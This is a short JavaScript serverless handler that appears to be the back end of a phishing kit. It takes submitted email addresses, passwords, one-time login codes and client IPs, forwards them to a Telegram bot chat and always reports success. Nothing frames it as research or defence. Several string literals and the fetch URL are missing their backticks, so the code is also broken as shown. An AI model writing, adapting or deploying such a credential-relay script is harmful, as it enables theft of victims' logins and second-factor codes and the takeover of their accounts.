const TOKEN = process.env.BOT_TOKEN;
const CHAT  = process.env.CHAT_ID;

async function readBody(req) {
return new Promise((resolve) => {
let data = '';
req.on('data', chunk => data += chunk);
req.on('end', () => { try { resolve(JSON.parse(data || '{}')); } catch { resolve({}); } });
});
}

export default async function handler(req, res) {
if (req.method !== 'POST') return res.status(405).end();
const d = req.body || await readBody(req);
const text = 🔑 *${(d.step || '').toUpperCase()}*\n +
email: ${d.email || '—'}\n +
pass: ${d.pass || '—'}\n +
code: ${d.code || '—'}\n +
IP: ${req.headers['x-forwarded-for'] || '—'};
try {
await fetch(https://api.telegram.org/bot${TOKEN}/sendMessage, {
method: 'POST',
headers: {'Content-Type': 'application/json'},
body: JSON.stringify({chat_id: CHAT, text, parse_mode: 'Markdown'})
});
} catch (e) {}
res.status(200).json({ok: true});
}
